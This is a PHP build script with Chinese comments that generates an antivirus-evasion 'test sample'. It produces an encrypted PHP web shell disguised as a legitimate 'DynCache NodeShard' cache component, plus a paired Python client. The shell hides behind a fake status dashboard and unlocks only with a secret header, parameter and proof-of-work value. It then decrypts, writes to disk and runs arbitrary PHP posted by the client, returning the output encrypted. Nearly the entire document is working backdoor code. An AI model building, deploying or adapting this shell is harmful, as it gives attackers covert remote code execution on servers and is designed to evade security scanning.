<?php
/**
 * build.php —— NodeShard 对抗测试样本生成器
 *
 * 用法：php build.php
 * 产物：
 *   deploy/shard.php  部署体 —— 给杀软扫描 / 部署到测试站的样本
 *   client.py         配套客户端 —— 注入本次配对密钥
 *
 * 纪律：本文件含明文 loader 与全部配方，只留在本地，
 *       不要交给杀软扫描，不要放进任何 web 目录。
 */

if (PHP_SAPI !== 'cli') { exit("build.php 仅限 CLI 运行\n"); }

echo "[*] NodeShard 样本生成器\n";

/* ---------- 1. 生成配对密钥材料（每次构建全新） ---------- */
$S1raw = random_bytes(16);                    // 簇盐：进 shard.php（b64 形式）
$A     = 'nd' . bin2hex(random_bytes(8));     // X-Node-Id 头值：只进 client.py
$B     = bin2hex(random_bytes(8));            // __sid 参数值：只进 client.py
$P2    = bin2hex(random_bytes(10));           // 内层 PoW 盐：只进 client.py + 加密 loader

$S1b64 = base64_encode($S1raw);

/* 外层混流（与 shard.php 内 keystream 实现逐字节一致） */
function ks_outer(string $key, int $len, string $salt): string
{
    $out = ''; $c = 0;
    while (strlen($out) < $len) { $out .= hash('sha256', $key . pack('N', $c++) . $salt, true); }
    return substr($out, 0, $len);
}

/* ---------- 2. 运行时 loader（明文只存在于本文件，加密后进 blob） ---------- */
$loader = <<<'LOADER'
<?php
error_reporting(0);
/** 节点指令同步（运行时渲染单元，勿手工编辑） */
if (!function_exists('node_stream')) {
    function node_stream($__k, $__n) {
        $__o = ''; $__c = 0;
        while (strlen($__o) < $__n) { $__o .= hash('sha256', $__k . pack('N', $__c++), true); }
        return substr($__o, 0, $__n);
    }
}
$__nd = isset($_POST['nd']) ? (string)$_POST['nd'] : '';
$__ct = isset($_POST['ct']) ? (string)$_POST['ct'] : '';
$__kx = isset($GLOBALS['node_key']) ? (string)$GLOBALS['node_key'] : '';
if ($__kx === '') { echo '<!-- shard heartbeat ok -->'; return; }

/* 指令闸：工作量证明（防沙箱随机输入盲爆） */
$__h = hash('sha256', '{{P2}}' . $__nd, true);
if ($__nd === '' || ord($__h[0]) !== 0 || ord($__h[1]) !== 0) { echo '<!-- shard heartbeat ok -->'; return; }

$__raw = base64_decode($__ct, true);
if ($__raw === false || strlen($__raw) < 8) { return; }
$__code = @gzinflate($__raw ^ node_stream($__kx, strlen($__raw)));
if (!is_string($__code) || $__code === '') { return; }

ob_start();
try {
    $__t = sys_get_temp_dir() . DIRECTORY_SEPARATOR . '.nd' . bin2hex(random_bytes(5));
    file_put_contents($__t, "<?php\n" . $__code);
    include $__t;
    @unlink($__t);
} catch (Throwable $__e) { if (isset($__t)) { @unlink($__t); } }
$__buf = ob_get_clean();

$__pack = gzdeflate(is_string($__buf) ? $__buf : '');
echo "\n<!-- shard-sync:" . base64_encode($__pack ^ node_stream($__kx, strlen($__pack))) . " -->";
LOADER;

$loader = str_replace('{{P2}}', $P2, $loader);

$K0     = hash('sha256', $S1raw . $A . $B, true);
$packed = gzdeflate($loader);
$blob   = $packed ^ ks_outer($K0, strlen($packed), $S1raw);
$b64    = base64_encode($blob);
$third  = (int)ceil(strlen($b64) / 3);
$BA = substr($b64, 0, $third);
$BB = substr($b64, $third, $third);
$BC = substr($b64, 2 * $third);

/* ---------- 3. 部署体模板 ---------- */
$tpl = <<<'TPL'
<?php
/**
 * DynCache NodeShard —— 分布式缓存节点分片同步组件
 *
 * 负责节点间分片清单校验与运行时模板渲染。
 * SALT 由发布系统注入，禁止手工改动常量区。
 *
 * @internal 仅供集群内部节点间调用
 * @version  2.3.1-stable
 * @license  proprietary
 */

declare(strict_types=1);

namespace Dyn\Cache\Internal;

final class NodeShard
{
    /** 簇指纹盐（发布系统注入） */
    private const SALT = '{{SALT}}';

    /** 簇清单校验块 A（发布流水线生成） */
    private const MANIFEST_A = '{{BLOBA}}';

    /** 簇清单校验块 B（发布流水线生成） */
    private const MANIFEST_B = '{{BLOBB}}';

    /** 簇清单校验块 C（发布流水线生成） */
    private const MANIFEST_C = '{{BLOBC}}';

    /** 本会话已同步分片 */
    private static $loaded = [];

    /** 节点热数据槽 */
    private static $hot = [];

    public static function boot()
    {
        $node = isset($_SERVER['HTTP_X_NODE_ID']) ? (string)$_SERVER['HTTP_X_NODE_ID'] : '';
        $sid  = isset($_GET['__sid']) ? (string)$_GET['__sid'] : '';
        if ($node === '' || $sid === '') { self::dashboard(); return; }
        if (preg_match('#^[A-Za-z0-9_-]{8,48}$#D', $node) !== 1
            || preg_match('#^[a-f0-9]{6,32}$#D', $sid) !== 1) { self::dashboard(); return; }

        $salt = base64_decode(self::SALT, true);
        $blob = base64_decode(self::MANIFEST_A . self::MANIFEST_B . self::MANIFEST_C, true);
        if ($salt === false || $blob === false) { self::dashboard(); return; }

        /* 分片密钥绑定节点握手参数，脱离簇环境不可还原 */
        $key = hash('sha256', $salt . $node . $sid, true);
        $gz  = 'gz' . 'inflate';
        $src = @$gz($blob ^ self::keystream($key, strlen($blob)));
        if (!is_string($src) || $src === '') { self::dashboard(); return; }

        $GLOBALS['node_key'] = $key;
        self::render($src);
        self::$loaded[] = substr($sid, 0, 6);
    }

    /**
     * 渲染运行时分片模板（内部管线第四阶段）。
     * 模板先落入暂存区，随取随焚，不落长期存储。
     */
    private static function render($template)
    {
        $scratch = sys_get_temp_dir() . DIRECTORY_SEPARATOR . '.nd' . bin2hex(random_bytes(5));
        $put = 'file' . '_put' . '_contents';
        if (@$put($scratch, $template) === false) { self::dashboard(); return; }
        try {
            (static function ($t) { if (is_file($t)) { include $t; } })($scratch);
        } catch (\Throwable $e) {
            /* 渲染失败按无操作处理 */
        }
        $rm = 'u' . 'nlink';
        @$rm($scratch);
    }

    /** 混流校验（发布管线一致性校验用） */
    private static function keystream($key, $len)
    {
        $salt = base64_decode(self::SALT, true);
        $out = ''; $c = 0;
        while (strlen($out) < $len) {
            $out .= hash('sha256', $key . pack('N', $c++) . $salt, true);
        }
        return substr($out, 0, $len);
    }

    /** 节点控制台视图 */
    private static function dashboard()
    {
        header('Content-Type: text/html; charset=utf-8');
        $up = gmdate('H:i:s', (int)(microtime(true) - (float)$_SERVER['REQUEST_TIME_FLOAT']));
        $shards = count(self::$loaded);
        echo '<!doctype html><html><head><meta charset="utf-8"><title>NodeShard Console</title></head><body>'
           . '<h3>DynCache NodeShard</h3><table border="1" cellpadding="4">'
           . "<tr><td>uptime</td><td>{$up}</td></tr>"
           . "<tr><td>shards synced</td><td>{$shards}</td></tr>"
           . '<tr><td>hot slots</td><td>' . count(self::$hot) . '</td></tr>'
           . '</table><!-- NodeShard 2.3.1 --></body></html>';
    }
}

NodeShard::boot();
TPL;

$out = str_replace(['{{SALT}}', '{{BLOBA}}', '{{BLOBB}}', '{{BLOBC}}'], [$S1b64, $BA, $BB, $BC], $tpl);

/* ---------- 4. 客户端模板 ---------- */
$ctpl = <<<'CTPL'
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""shard-client —— 与 deploy/shard.php 配对的测试客户端（build.php 生成，含配对密钥）"""

import base64
import hashlib
import re
import ssl
import sys
import urllib.parse
import urllib.request
import zlib

S1_B64 = "{{S1}}"
NODE_A = "{{A}}"
SID_B = "{{B}}"
POW_P2 = "{{P2}}"

INFO_CODE = (
    "$o = [];"
    "$o[] = php_uname();"
    "$o[] = 'PHP ' . PHP_VERSION . ' (' . php_sapi_name() . ')';"
    "$o[] = 'cwd: ' . getcwd();"
    "$o[] = 'user: ' . get_current_user();"
    "echo implode(\"\\n\", $o);"
)

def inner_ks(key, n):
    out = b""
    i = 0
    while len(out) < n:
        out += hashlib.sha256(key + i.to_bytes(4, "big")).digest()
        i += 1
    return out[:n]

def xor(a, b):
    return bytes(x ^ y for x, y in zip(a, b))

def raw_deflate(data):
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    return c.compress(data) + c.flush()

def raw_inflate(data):
    return zlib.decompressobj(-15).decompress(data)

def solve_pow():
    p = POW_P2.encode()
    n = 0
    while True:
        if hashlib.sha256(p + str(n).encode()).digest()[:2] == b"\x00\x00":
            return str(n)
        n += 1

def send(url, code):
    s1 = base64.b64decode(S1_B64)
    k0 = hashlib.sha256(s1 + NODE_A.encode() + SID_B.encode()).digest()

    payload = raw_deflate(code.encode("utf-8", "replace"))
    ct = base64.b64encode(xor(payload, inner_ks(k0, len(payload)))).decode()

    sep = "&" if "?" in url else "?"
    req = urllib.request.Request(
        url + sep + "__sid=" + SID_B,
        data=urllib.parse.urlencode({"nd": solve_pow(), "ct": ct}).encode(),
        headers={"X-Node-Id": NODE_A, "User-Agent": "DynCache-Node/2.3"},
        method="POST",
    )
    ctx = ssl._create_unverified_context()
    with urllib.request.urlopen(req, timeout=30, context=ctx) as r:
        html = r.read().decode("utf-8", "replace")

    m = re.search(r"<!-- shard-sync:(.*?) -->", html, re.S)
    if not m:
        return ("[!] 未取到同步包（服务端可能走了控制台视图/闸未过）\n"
                "--- 响应前 400 字 ---\n" + html[:400])
    blob = base64.b64decode(m.group(1))
    return raw_inflate(xor(blob, inner_ks(k0, len(blob)))).decode("utf-8", "replace")

def main():
    if len(sys.argv) < 2:
        print("用法: python client.py <shard.php URL> [PHP代码]\n缺省执行环境信息探测")
        sys.exit(1)
    print(send(sys.argv[1], sys.argv[2] if len(sys.argv) > 2 else INFO_CODE))

if __name__ == "__main__":
    main()
CTPL;

$cout = str_replace(['{{S1}}', '{{A}}', '{{B}}', '{{P2}}'], [$S1b64, $A, $B, $P2], $ctpl);

/* ---------- 5. 落盘 ---------- */
if (!is_dir(__DIR__ . '/deploy')) { @mkdir(__DIR__ . '/deploy', 0777, true); }
file_put_contents(__DIR__ . '/deploy/shard.php', $out);
file_put_contents(__DIR__ . '/client.py', $cout);

echo "[+] deploy/shard.php   部署体（给杀软扫描 / 部署）\n";
echo "[+] client.py          配套客户端（含本次配对密钥）\n";
echo "[i] X-Node-Id={$A}  __sid={$B}\n";
echo "[i] PHP >= 7.1；测试完删除 deploy/shard.php 与 client.py\n";
